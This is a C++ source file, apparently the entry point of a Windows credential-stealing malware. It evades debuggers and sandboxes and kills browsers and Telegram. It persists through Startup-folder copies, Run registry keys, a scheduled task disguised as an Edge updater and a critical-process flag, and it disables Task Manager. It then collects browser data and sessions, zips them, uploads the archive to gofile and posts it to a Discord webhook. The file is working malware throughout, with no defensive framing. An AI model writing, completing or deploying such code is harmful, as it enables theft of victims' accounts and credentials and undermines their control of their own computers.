#include "common.hpp"
#include "antidebug.hpp"
#include "stealer.hpp"
#include "exfil.hpp"
#include <tlhelp32.h>
#include <shlobj.h>

static void set_dpi_aware() {
    HMODULE user32 = GetModuleHandleW(L"user32.dll");
    if (user32) {
        typedef BOOL (WINAPI *SetDpiCtx_t)(HANDLE);
        auto set_ctx = (SetDpiCtx_t)GetProcAddress(user32, "SetProcessDpiAwarenessContext");
        if (set_ctx) {
            // DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2 == (HANDLE)-4
            if (set_ctx((HANDLE)(INT_PTR)-4)) return;
        }
    }
    SetProcessDPIAware();
}

static int terminate_matching_browsers(const wchar_t* const* targets, size_t count) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    int killed = 0;
    PROCESSENTRY32W pe = {sizeof(pe)};
    if (Process32FirstW(snap, &pe)) {
        do {
            for (size_t i = 0; i < count; i++) {
                if (lstrcmpiW(pe.szExeFile, targets[i]) == 0) {
                    HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                    if (h) {
                        if (TerminateProcess(h, 0)) killed++;
                        CloseHandle(h);
                    }
                    break;
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return killed;
}

static void kill_browsers() {
    const wchar_t* targets[] = {
        L"brave.exe", L"chrome.exe", L"msedge.exe", L"firefox.exe",
        L"opera.exe", L"launcher.exe", L"vivaldi.exe", L"yandexbrowser.exe",
        L"telegram.exe",
    };
    // Terminate, then poll until the processes really exit (up to 6 s).
    for (int i = 0; i < 30; i++) {
        int killed = terminate_matching_browsers(targets, sizeof(targets) / sizeof(targets[0]));
        if (killed == 0 && i > 0) break;
        Sleep(200);
    }
}

[[maybe_unused]] static void reg_write_run(HKEY root, const std::wstring& value, const std::wstring& name) {
    HKEY key = NULL;
    if (RegOpenKeyExW(root, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_SET_VALUE, &key) == ERROR_SUCCESS) {
        RegSetValueExW(key, name.c_str(), 0, REG_SZ, (const BYTE*)value.c_str(),
                       (DWORD)((value.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(key);
    }
}

[[maybe_unused]] static void make_critical() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return;
    typedef LONG (NTAPI *RtlSetProcessIsCritical_t)(BOOLEAN, PBOOLEAN, BOOLEAN);
    auto fn = (RtlSetProcessIsCritical_t)GetProcAddress(ntdll, "RtlSetProcessIsCritical");
    if (!fn) return;
    AntiDebug::enable_debug_privilege();
    fn(TRUE, NULL, FALSE);
}

[[maybe_unused]] static void create_hourly_task(const std::wstring& exe_path) {
    Paths p;
    std::wstring task = L"MicrosoftEdgeUpdateTaskMachine" + rand_hex(4);
    std::wstring schtasks = join_path(p.system32, L"schtasks.exe");
    std::wstring cmd = L"\"" + schtasks + L"\" /create /sc hourly /mo 1 /tn \"" + task +
                       L"\" /tr \"" + exe_path + L"\" /f";
    run_process(cmd, 15000);
}

static void startup_persistence(bool admin) {
    (void)admin;
    wchar_t src_buf[MAX_PATH] = {0};
    GetModuleFileNameW(NULL, src_buf, MAX_PATH);
    std::wstring src = src_buf;
    std::wstring fname = PathFindFileNameW(src_buf);
    (void)fname;
    Paths p;

    std::wstring rand_name = rand_hex(12);
    std::wstring sys_name = join_path(p.system32, rand_name + L".exe");
    bool sys_copied = false;

#ifdef PERSIST_STARTUP
    std::wstring startup = join_path(join_path(p.appdata_roaming,
        L"Microsoft\\Windows\\Start Menu\\Programs\\Startup"), fname);
    if (!file_exists(startup)) CopyFileW(src.c_str(), startup.c_str(), TRUE);
#endif

#ifdef PERSIST_SYS32
    if (admin) sys_copied = CopyFileW(src.c_str(), sys_name.c_str(), FALSE) != 0;
#endif

#ifdef PERSIST_REGUSER
    reg_write_run(HKEY_CURRENT_USER, src, fname);
#endif

#ifdef PERSIST_REGHKLM
    if (admin) reg_write_run(HKEY_LOCAL_MACHINE, sys_copied ? sys_name : src, rand_name);
#else
    (void)sys_copied;
    (void)sys_name;
#endif

#ifdef PERSIST_SCHTASKS
    if (admin) create_hourly_task(sys_copied ? sys_name : src);
#else
    (void)rand_name;
#endif

#ifdef PERSIST_CRITICAL
    if (admin) make_critical();
#endif
}

static void block_task_manager(bool block) {
    HKEY hkey = NULL;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE,
            L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System",
            0, NULL, 0, KEY_SET_VALUE, NULL, &hkey, NULL) == ERROR_SUCCESS) {
        DWORD val = block ? 1 : 0;
        RegSetValueExW(hkey, L"DisableTaskMgr", 0, REG_DWORD, (BYTE*)&val, sizeof(val));
        RegCloseKey(hkey);
    }
}

static HANDLE acquire_single_instance() {
    // Local-session mutex so a scheduled task or second launch does not stack copies.
    HANDLE mutex = CreateMutexW(NULL, TRUE, L"Local\\{8E4F2A71-5C3D-4B92-9E6A-1F7C0D3B5A21}");
    if (!mutex) return NULL;
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        CloseHandle(mutex);
        return NULL;
    }
    return mutex;
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    set_dpi_aware();

    HANDLE mutex = acquire_single_instance();
    if (!mutex) return 0;

    auto cleanup = [&](Stealer& st, bool task_mgr_blocked) {
        delete_path(st.zip_path);
        delete_path(st.staging_dir);
        if (task_mgr_blocked) block_task_manager(false);
        if (mutex) CloseHandle(mutex);
        mutex = NULL;
    };

    // Random delay + environment gate before any side effect.
    Sleep(1200 + (DWORD)(next_rand64() % 2800));
    if (!AntiDebug::passes_environment_check()) {
        CloseHandle(mutex);
        return 0;
    }

    bool admin = AntiDebug::is_admin();
    kill_browsers();
    startup_persistence(admin);

    bool task_mgr_blocked = false;
#ifdef PERSIST_BLOCK_TASKMGR
    if (admin) {
        block_task_manager(true);
        task_mgr_blocked = true;
    }
#endif

    Stealer st;
    st.collect_all();
    st.start_browser_bypass();
    st.collect_sessions();

    if (!Exfil::create_zip(st.zip_path, st.data)) {
        cleanup(st, task_mgr_blocked);
        return 1;
    }

    std::wstring gofile_url = Exfil::upload_gofile(st.zip_path);
    Exfil::send_discord_webhook(WEBHOOK_URL, gofile_url, st.zip_path, st.data);

    cleanup(st, task_mgr_blocked);
    return 0;
}
